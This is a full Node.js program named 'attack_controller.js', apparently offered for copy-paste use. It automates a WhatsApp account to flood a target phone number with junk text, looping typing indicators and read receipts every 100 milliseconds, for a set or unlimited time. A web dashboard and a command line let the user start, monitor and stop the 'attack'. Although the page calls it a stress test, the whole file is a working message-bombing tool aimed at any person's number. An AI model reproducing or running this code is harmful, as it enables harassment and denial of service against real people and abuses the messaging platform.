// attack_controller.js
// FULL COMPLETE CODE - Copy paste seluruhnya

const express = require('express');
const http = require('http');
const socketIo = require('socket.io');
const { Client, LocalAuth } = require('whatsapp-web.js');
const fs = require('fs');
const readline = require('readline');
const chalk = require('chalk');
const cron = require('node-cron');

const app = express();
const server = http.createServer(app);
const io = socketIo(server);

let activeAttack = false;
let currentTarget = null;
let attackStartTime = null;
let attackDuration = null;
let attackInterval = null;
let stats = {
    sent: 0,
    failed: 0,
    lastRate: 0,
    lastSecond: 0,
    history: []
};

let client = null;
let emergencyStopFlag = false;

function normalizePhoneNumber(input) {
    let cleaned = input.replace(/[^0-9]/g, '');
    if (cleaned.startsWith('0')) {
        cleaned = '62' + cleaned.substring(1);
    }
    if (!cleaned.startsWith('62')) {
        cleaned = '62' + cleaned;
    }
    return cleaned + '@c.us';
}

function parseDuration(input) {
    if (input === '0' || input.toLowerCase() === 'unlimited' || input.toLowerCase() === 'inf') {
        return null;
    }
    
    const match = input.match(/^(\d+)([smh]?)$/);
    if (!match) return 300;
    
    const value = parseInt(match[1]);
    const unit = match[2] || 's';
    
    switch(unit) {
        case 's': return value;
        case 'm': return value * 60;
        case 'h': return value * 3600;
        default: return value;
    }
}

function formatDuration(seconds) {
    if (seconds === null) return 'UNLIMITED';
    const hours = Math.floor(seconds / 3600);
    const minutes = Math.floor((seconds % 3600) / 60);
    const secs = seconds % 60;
    return `${hours > 0 ? hours + 'h ' : ''}${minutes > 0 ? minutes + 'm ' : ''}${secs}s`;
}

function formatTimestamp() {
    return new Date().toLocaleTimeString('id-ID');
}

async function initWhatsAppClient() {
    return new Promise((resolve, reject) => {
        const tempClient = new Client({
            authStrategy: new LocalAuth({ dataPath: './attack_session' }),
            puppeteer: { 
                headless: true, 
                args: ['--no-sandbox', '--disable-setuid-sandbox']
            }
        });
        
        let timeout = setTimeout(() => reject(new Error('WhatsApp init timeout')), 30000);
        
        tempClient.on('ready', () => {
            clearTimeout(timeout);
            resolve(tempClient);
        });
        
        tempClient.on('auth_failure', (msg) => {
            clearTimeout(timeout);
            reject(new Error(`Auth failure: ${msg}`));
        });
        
        tempClient.initialize();
    });
}

async function sendAttackMessage(method) {
    if (!client) return;
    
    const methods = {
        text: async () => {
            const payload = `[${Date.now()}] ${'X'.repeat(Math.floor(Math.random() * 500))}`;
            await client.sendMessage(currentTarget, payload);
        },
        typing: async () => {
            const chat = await client.getChatById(currentTarget);
            await chat.sendStateTyping();
            await new Promise(r => setTimeout(r, 100));
            await chat.clearState();
        },
        seen: async () => {
            const chat = await client.getChatById(currentTarget);
            await chat.sendSeen();
        },
        mixed: async () => {
            const rand = Math.random();
            if (rand < 0.6) await methods.text();
            else if (rand < 0.8) await methods.typing();
            else await methods.seen();
        }
    };
    
    const selected = methods[method] || methods.mixed;
    await selected();
}

async function startAttack(targetNumber, durationSec, method = 'mixed') {
    if (activeAttack) {
        console.log(chalk.yellow('[!] Attack already active. Stop current attack first.'));
        return false;
    }
    
    currentTarget = normalizePhoneNumber(targetNumber);
    attackDuration = durationSec;
    attackStartTime = Date.now();
    activeAttack = true;
    emergencyStopFlag = false;
    stats = { sent: 0, failed: 0, lastRate: 0, lastSecond: 0, history: [] };
    
    console.log(chalk.green(`\n[+] ATTACK STARTED at ${formatTimestamp()}`));
    console.log(chalk.cyan(`    Target: ${currentTarget}`));
    console.log(chalk.cyan(`    Durasi: ${formatDuration(attackDuration)}`));
    console.log(chalk.cyan(`    Metode: ${method}\n`));
    
    io.emit('attack_started', {
        target: currentTarget,
        duration: attackDuration,
        method: method,
        startTime: attackStartTime
    });
    
    if (!client) {
        try {
            client = await initWhatsAppClient();
            console.log(chalk.green('[+] WhatsApp client ready'));
        } catch (err) {
            console.log(chalk.red(`[!] Failed to init client: ${err.message}`));
            activeAttack = false;
            return false;
        }
    }
    
    let lastStatTime = Date.now();
    let messagesThisSecond = 0;
    
    attackInterval = setInterval(async () => {
        if (!activeAttack || emergencyStopFlag) {
            clearInterval(attackInterval);
            return;
        }
        
        if (attackDuration !== null) {
            const elapsed = (Date.now() - attackStartTime) / 1000;
            if (elapsed >= attackDuration) {
                console.log(chalk.yellow(`\n[!] Durasi habis. Menghentikan attack...`));
                await stopAttack('duration_expired');
                return;
            }
        }
        
        try {
            await sendAttackMessage(method);
            stats.sent++;
            messagesThisSecond++;
        } catch (err) {
            stats.failed++;
            console.log(chalk.red(`[!] Send error: ${err.message.substring(0, 100)}`));
        }
        
        const now = Date.now();
        if (now - lastStatTime >= 1000) {
            stats.lastRate = messagesThisSecond;
            stats.history.push({ time: now, rate: messagesThisSecond, sent: stats.sent });
            if (stats.history.length > 60) stats.history.shift();
            
            io.emit('stats_update', {
                sent: stats.sent,
                failed: stats.failed,
                rate: stats.lastRate,
                remaining: attackDuration ? Math.max(0, attackDuration - ((now - attackStartTime) / 1000)) : null,
                target: currentTarget,
                active: activeAttack
            });
            
            const remaining = attackDuration ? formatDuration(Math.max(0, attackDuration - ((now - attackStartTime) / 1000))) : '∞';
            process.stdout.write(`\r${chalk.cyan('[STATS]')} Terkirim: ${stats.sent} | Gagal: ${stats.failed} | Rate: ${stats.lastRate} msg/s | Sisa: ${remaining}     `);
            
            messagesThisSecond = 0;
            lastStatTime = now;
        }
    }, 100);
    
    return true;
}

async function stopAttack(reason = 'manual') {
    if (!activeAttack) {
        console.log(chalk.yellow('[!] No active attack to stop.'));
        return;
    }
    
    activeAttack = false;
    if (attackInterval) clearInterval(attackInterval);
    
    const duration = (Date.now() - attackStartTime) / 1000;
    console.log(chalk.yellow(`\n\n[!] ATTACK STOPPED at ${formatTimestamp()}`));
    console.log(chalk.cyan(`    Reason: ${reason}`));
    console.log(chalk.cyan(`    Duration: ${formatDuration(duration)}`));
    console.log(chalk.cyan(`    Total sent: ${stats.sent} | Failed: ${stats.failed}`));
    
    io.emit('attack_stopped', { reason, stats, duration });
    
    if (client) {
        try {
            await client.destroy();
        } catch(e) {}
        client = null;
    }
}

async function emergencyKill() {
    console.log(chalk.red('\n[!!!] EMERGENCY KILL ACTIVATED [!!!]'));
    emergencyStopFlag = true;
    activeAttack = false;
    if (attackInterval) clearInterval(attackInterval);
    
    if (client) {
        try {
            await client.destroy();
        } catch(e) {}
        client = null;
    }
    
    try {
        fs.rmSync('./attack_session', { recursive: true, force: true });
    } catch(e) {}
    
    console.log(chalk.red('[!!!] All processes terminated. Session cleared.'));
    io.emit('emergency_kill', { timestamp: Date.now() });
}

function setupWebDashboard() {
    app.set('view engine', 'ejs');
    app.use(express.static('public'));
    app.use(express.json());
    app.use(express.urlencoded({ extended: true }));
    
    app.get('/', (req, res) => {
        res.send(`
        <!DOCTYPE html>
        <html>
        <head>
            <title>WA Stress Test Controller</title>
            <meta charset="utf-8">
            <meta name="viewport" content="width=device-width, initial-scale=1">
            <script src="https://cdn.socket.io/4.5.0/socket.io.min.js"></script>
            <style>
                * { margin: 0; padding: 0; box-sizing: border-box; }
                body { font-family: 'Courier New', monospace; background: #0a0a0a; color: #0f0; padding: 20px; }
                .container { max-width: 1200px; margin: 0 auto; }
                h1 { color: #0f0; border-bottom: 2px solid #0f0; padding-bottom: 10px; margin-bottom: 20px; }
                .panel { background: #111; border: 1px solid #0f0; padding: 20px; margin-bottom: 20px; border-radius: 8px; }
                .panel h2 { margin-bottom: 15px; font-size: 18px; }
                input, select, button { background: #222; color: #0f0; border: 1px solid #0f0; padding: 10px; margin: 5px; font-family: monospace; }
                button { cursor: pointer; font-weight: bold; }
                button:hover { background: #0f0; color: #000; }
                .stats { display: grid; grid-template-columns: repeat(4, 1fr); gap: 15px; margin-bottom: 20px; }
                .stat-card { background: #111; border: 1px solid #0f0; padding: 15px; text-align: center; border-radius: 8px; }
                .stat-value { font-size: 32px; font-weight: bold; }
                .stat-label { font-size: 12px; margin-top: 5px; color: #888; }
                .danger { border-color: #f00; color: #f00; }
                .danger button { border-color: #f00; color: #f00; }
                .danger button:hover { background: #f00; color: #000; }
                .log { background: #111; border: 1px solid #0f0; height: 300px; overflow-y: scroll; padding: 10px; font-size: 12px; }
                .log-entry { margin: 5px 0; font-family: monospace; }
                .status-badge { display: inline-block; padding: 5px 10px; border-radius: 4px; font-weight: bold; }
                .status-active { background: #0f0; color: #000; }
                .status-inactive { background: #333; color: #888; }
                .flex { display: flex; gap: 10px; flex-wrap: wrap; }
                .mt-20 { margin-top: 20px; }
                .text-center { text-align: center; }
            </style>
        </head>
        <body>
            <div class="container">
                <h1>WHATSAPP STRESS TEST CONTROLLER</h1>
                
                <div class="panel">
                    <h2>CONTROL PANEL</h2>
                    <div class="flex">
                        <input type="text" id="targetInput" placeholder="Nomor target (contoh: 6281234567890)" style="flex: 2;">
                        <input type="text" id="durationInput" placeholder="Durasi (60, 5m, 2h, 0=unlimited)" style="flex: 1;">
                        <select id="methodSelect" style="flex: 1;">
                            <option value="mixed">Mixed</option>
                            <option value="text">Text Flood</option>
                            <option value="typing">Typing Loop</option>
                            <option value="seen">Seen Receipt</option>
                        </select>
                        <button id="startBtn" style="background: #0f0; color: #000;">START ATTACK</button>
                        <button id="stopBtn" style="background: #f90;">STOP</button>
                    </div>
                    <div class="flex mt-20">
                        <button id="emergencyBtn" class="danger" style="background: #f00; color: #000;">EMERGENCY KILL</button>
                    </div>
                </div>
                
                <div class="stats">
                    <div class="stat-card">
                        <div class="stat-value" id="statSent">0</div>
                        <div class="stat-label">Messages Sent</div>
                    </div>
                    <div class="stat-card">
                        <div class="stat-value" id="statFailed">0</div>
                        <div class="stat-label">Failed</div>
                    </div>
                    <div class="stat-card">
                        <div class="stat-value" id="statRate">0</div>
                        <div class="stat-label">Msg/sec</div>
                    </div>
                    <div class="stat-card">
                        <div class="stat-value" id="statRemaining">-</div>
                        <div class="stat-label">Time Remaining</div>
                    </div>
                </div>
                
                <div class="panel">
                    <h2>STATUS</h2>
                    <div id="statusDisplay">
                        <span class="status-badge status-inactive">INACTIVE</span>
                        <span id="targetDisplay">No target</span>
                    </div>
                </div>
                
                <div class="panel">
                    <h2>EVENT LOG</h2>
                    <div id="logContainer" class="log">
                        <div class="log-entry">System ready. Web dashboard online.</div>
                    </div>
                </div>
            </div>
            
            <script>
                const socket = io();
                
                function addLog(msg, type) {
                    const logDiv = document.getElementById('logContainer');
                    const colors = { info: '#0f0', error: '#f00', warn: '#f90', success: '#0f0' };
                    const color = colors[type] || '#0f0';
                    const entry = document.createElement('div');
                    entry.className = 'log-entry';
                    entry.style.color = color;
                    entry.innerHTML = '[' + new Date().toLocaleTimeString() + '] ' + msg;
                    logDiv.appendChild(entry);
                    logDiv.scrollTop = logDiv.scrollHeight;
                }
                
                function formatDuration(sec) {
                    if (sec === null) return '∞';
                    const h = Math.floor(sec / 3600);
                    const m = Math.floor((sec % 3600) / 60);
                    const s = Math.floor(sec % 60);
                    return (h > 0 ? h + 'h ' : '') + (m > 0 ? m + 'm ' : '') + s + 's';
                }
                
                socket.on('connect', () => addLog('WebSocket connected', 'success'));
                socket.on('attack_started', (data) => {
                    addLog('ATTACK STARTED on ' + data.target, 'success');
                    document.querySelector('.status-badge').className = 'status-badge status-active';
                    document.querySelector('.status-badge').innerText = 'ACTIVE';
                });
                socket.on('attack_stopped', (data) => {
                    addLog('ATTACK STOPPED. Reason: ' + data.reason + '. Sent: ' + (data.stats ? data.stats.sent : 0), 'warn');
                    document.querySelector('.status-badge').className = 'status-badge status-inactive';
                    document.querySelector('.status-badge').innerText = 'INACTIVE';
                });
                socket.on('emergency_kill', () => addLog('EMERGENCY KILL ACTIVATED', 'error'));
                socket.on('stats_update', (stats) => {
                    document.getElementById('statSent').innerText = stats.sent;
                    document.getElementById('statFailed').innerText = stats.failed;
                    document.getElementById('statRate').innerText = stats.rate;
                    document.getElementById('statRemaining').innerText = stats.remaining !== null ? formatDuration(stats.remaining) : '∞';
                    document.getElementById('targetDisplay').innerHTML = stats.target;
                });
                
                document.getElementById('startBtn').onclick = () => {
                    const target = document.getElementById('targetInput').value;
                    const duration = document.getElementById('durationInput').value || '5m';
                    const method = document.getElementById('methodSelect').value;
                    if (!target) { addLog('ERROR: Target number required', 'error'); return; }
                    fetch('/api/start', {
                        method: 'POST',
                        headers: { 'Content-Type': 'application/json' },
                        body: JSON.stringify({ target, duration, method })
                    }).then(res => res.json()).then(data => addLog(data.message, 'success')).catch(err => addLog(err, 'error'));
                };
                
                document.getElementById('stopBtn').onclick = () => {
                    fetch('/api/stop', { method: 'POST' }).then(res => res.json()).then(data => addLog(data.message, 'warn'));
                };
                
                document.getElementById('emergencyBtn').onclick = () => {
                    if (confirm('EMERGENCY KILL will terminate ALL processes. Continue?')) {
                        fetch('/api/emergency', { method: 'POST' }).then(res => res.json()).then(data => addLog(data.message, 'error'));
                    }
                };
            </script>
        </body>
        </html>
        `);
    });
    
    app.post('/api/start', async (req, res) => {
        const { target, duration, method } = req.body;
        const durationSec = parseDuration(duration);
        await startAttack(target, durationSec, method);
        res.json({ success: true, message: `Attack started on ${target}` });
    });
    
    app.post('/api/stop', async (req, res) => {
        await stopAttack('web_dashboard');
        res.json({ success: true, message: 'Attack stopped' });
    });
    
    app.post('/api/emergency', async (req, res) => {
        await emergencyKill();
        res.json({ success: true, message: 'Emergency kill executed' });
    });
    
    app.get('/api/status', (req, res) => {
        res.json({
            active: activeAttack,
            target: currentTarget,
            stats: stats,
            duration: attackDuration,
            elapsed: attackStartTime ? (Date.now() - attackStartTime) / 1000 : 0
        });
    });
}

function setupCLI() {
    const rl = readline.createInterface({
        input: process.stdin,
        output: process.stdout
    });
    
    console.log(chalk.bold.cyan('\nWHATSAPP STRESS TEST CONTROLLER v2.0'));
    console.log(chalk.yellow('Commands: start <nomor> <durasi> | stop | kill | status | q\n'));
    
    rl.on('line', async (input) => {
        const parts = input.trim().split(' ');
        const cmd = parts[0].toLowerCase();
        
        switch(cmd) {
            case 'start':
                if (parts.length < 3) {
                    console.log(chalk.red('Usage: start <nomor> <durasi>'));
                    break;
                }
                const target = parts[1];
                const durasi = parseDuration(parts[2]);
                const metode = parts[3] || 'mixed';
                await startAttack(target, durasi, metode);
                break;
            case 'stop':
                await stopAttack('cli_command');
                break;
            case 'kill':
                await emergencyKill();
                break;
            case 'status':
                if (activeAttack) {
                    const elapsed = (Date.now() - attackStartTime) / 1000;
                    console.log(chalk.green(`\nACTIVE ATTACK`));
                    console.log(`  Target: ${currentTarget}`);
                    console.log(`  Terkirim: ${stats.sent} | Gagal: ${stats.failed}`);
                    console.log(`  Rate: ${stats.lastRate} msg/s\n`);
                } else {
                    console.log(chalk.yellow('\nNo active attack\n'));
                }
                break;
            case 'q':
            case 'exit':
                console.log(chalk.yellow('\nShutting down...'));
                if (activeAttack) await stopAttack('user_exit');
                await emergencyKill();
                process.exit(0);
                break;
            default:
                if (input.trim()) console.log(chalk.red(`Unknown command: ${cmd}`));
        }
    });
    
    return rl;
}

async function main() {
    console.log(chalk.bold.cyan('\n[+] Initializing Attack Controller...\n'));
    
    setupWebDashboard();
    setupCLI();
    
    server.listen(3000, '0.0.0.0', () => {
        console.log(chalk.green(`[+] Web Dashboard: http://localhost:3000`));
        console.log(chalk.cyan('[+] Ready for commands\n'));
    });
}

process.on('SIGINT', async () => {
    console.log(chalk.yellow('\n\n[!] SIGINT received. Shutting down...'));
    if (activeAttack) await stopAttack('sigint');
    await emergencyKill();
    process.exit(0);
});

main().catch(console.error);